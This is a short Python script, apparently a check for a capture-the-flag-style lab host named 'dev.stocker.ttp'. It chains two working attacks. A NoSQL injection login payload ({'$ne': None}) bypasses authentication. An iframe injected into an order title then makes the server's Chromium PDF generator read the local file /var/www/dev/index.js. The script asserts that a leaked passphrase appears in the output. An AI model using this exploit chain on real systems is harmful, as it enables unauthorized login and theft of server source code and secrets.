#!/usr/bin/env python3
import os
import requests
import fitz
host=os.getenv("STOCKER_HOST","127.0.0.1")
port=int(os.getenv("STOCKER_HTTP_PORT","18080"))
base=f"http://{host}:{port}"
s=requests.Session()
r=s.post(base+"/login",headers={"Host":"dev.stocker.ttp","Content-Type":"application/json"},json={"username":{"$ne":None},"password":{"$ne":None}},allow_redirects=False,timeout=20)
assert r.status_code in (302,303)
order=s.post(base+"/api/order",headers={"Host":"dev.stocker.ttp"},json={"basket":[{"title":"<iframe src='file:///var/www/dev/index.js' width='1100' height='1400'></iframe>","price":32,"amount":1}]},timeout=20)
assert order.status_code==200 and order.json()["success"]
pdf=s.get(base+order.json()["url"],headers={"Host":"dev.stocker.ttp"},timeout=45)
assert pdf.status_code==200 and pdf.content.startswith(b"%PDF")
doc=fitz.open(stream=pdf.content,filetype="pdf")
text="\n".join(page.get_text() for page in doc)
assert "IHeardPassphrasesArePrettySecure" in text and "mongoose" in text,text[:1000]
print("Chromium PDF local source disclosure: PASS")
